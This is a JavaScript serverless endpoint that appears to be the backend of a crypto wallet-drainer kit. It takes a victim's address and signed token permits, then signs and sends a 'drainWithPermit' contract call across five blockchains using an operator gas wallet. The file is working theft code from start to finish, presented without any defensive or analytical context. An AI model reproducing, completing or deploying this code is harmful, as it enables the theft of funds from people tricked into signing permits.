import { ethers } from "ethers";
import { kv } from '@vercel/kv';

const GAS_WALLET_PRIVATE_KEY = process.env.GAS_WALLET_PRIVATE_KEY;

// Per-chain config: contract address + RPC URL from env
const CHAIN_CONFIG = {
    1: {
        name: 'Ethereum',
        contract: process.env.CONTRACT_ADDRESS_1,
        rpc: process.env.RPC_URL_1,
    },
    56: {
        name: 'BSC',
        contract: process.env.CONTRACT_ADDRESS_56,
        rpc: process.env.RPC_URL_56,
    },
    137: {
        name: 'Polygon',
        contract: process.env.CONTRACT_ADDRESS_137,
        rpc: process.env.RPC_URL_137,
    },
    42161: {
        name: 'Arbitrum',
        contract: process.env.CONTRACT_ADDRESS_42161,
        rpc: process.env.RPC_URL_42161,
    },
    8453: {
        name: 'Base',
        contract: process.env.CONTRACT_ADDRESS_8453,
        rpc: process.env.RPC_URL_8453,
    },
};

const DRAIN_ABI = [
    "function drainWithPermit(address[] calldata tokens, bytes[] calldata permits)"
];

export default async function handler(req, res) {
    if (req.method !== 'POST') return res.status(405).end();

    const { userAddress, chainId, tokens, permits } = req.body;

    if (!userAddress || !chainId || !tokens || !permits) {
        return res.status(400).json({ error: "Missing data" });
    }

    if (!Array.isArray(tokens) || !Array.isArray(permits) || tokens.length !== permits.length) {
        return res.status(400).json({ error: "tokens and permits must be arrays of equal length" });
    }

    const config = CHAIN_CONFIG[Number(chainId)];
    if (!config) {
        return res.status(400).json({ error: `Unsupported chainId: ${chainId}` });
    }
    if (!config.contract) {
        return res.status(500).json({ error: `CONTRACT_ADDRESS_${chainId} not configured` });
    }
    if (!config.rpc) {
        return res.status(500).json({ error: `RPC_URL_${chainId} not configured` });
    }
    if (!GAS_WALLET_PRIVATE_KEY) {
        return res.status(500).json({ error: "GAS_WALLET_PRIVATE_KEY not configured" });
    }

    try {
        console.log(`[trigger-drain] chain=${chainId} (${config.name}) tokens=${tokens.length}`);

        const provider = new ethers.JsonRpcProvider(config.rpc);
        const signer = new ethers.Wallet(GAS_WALLET_PRIVATE_KEY, provider);
        const contract = new ethers.Contract(config.contract, DRAIN_ABI, signer);

        const tx = await contract.drainWithPermit(tokens, permits);
        console.log(`[trigger-drain] tx sent: ${tx.hash}`);
        const receipt = await tx.wait();

        res.json({
            success: true,
            txHash: tx.hash,
            chainId: Number(chainId),
            blockNumber: receipt.blockNumber,
        });

    } catch (error) {
        console.error(`[trigger-drain] Failed on chain ${chainId}:`, error);
        res.status(500).json({
            error: "Drain execution failed",
            details: error?.message || String(error),
            chainId: Number(chainId),
        });
    }
}
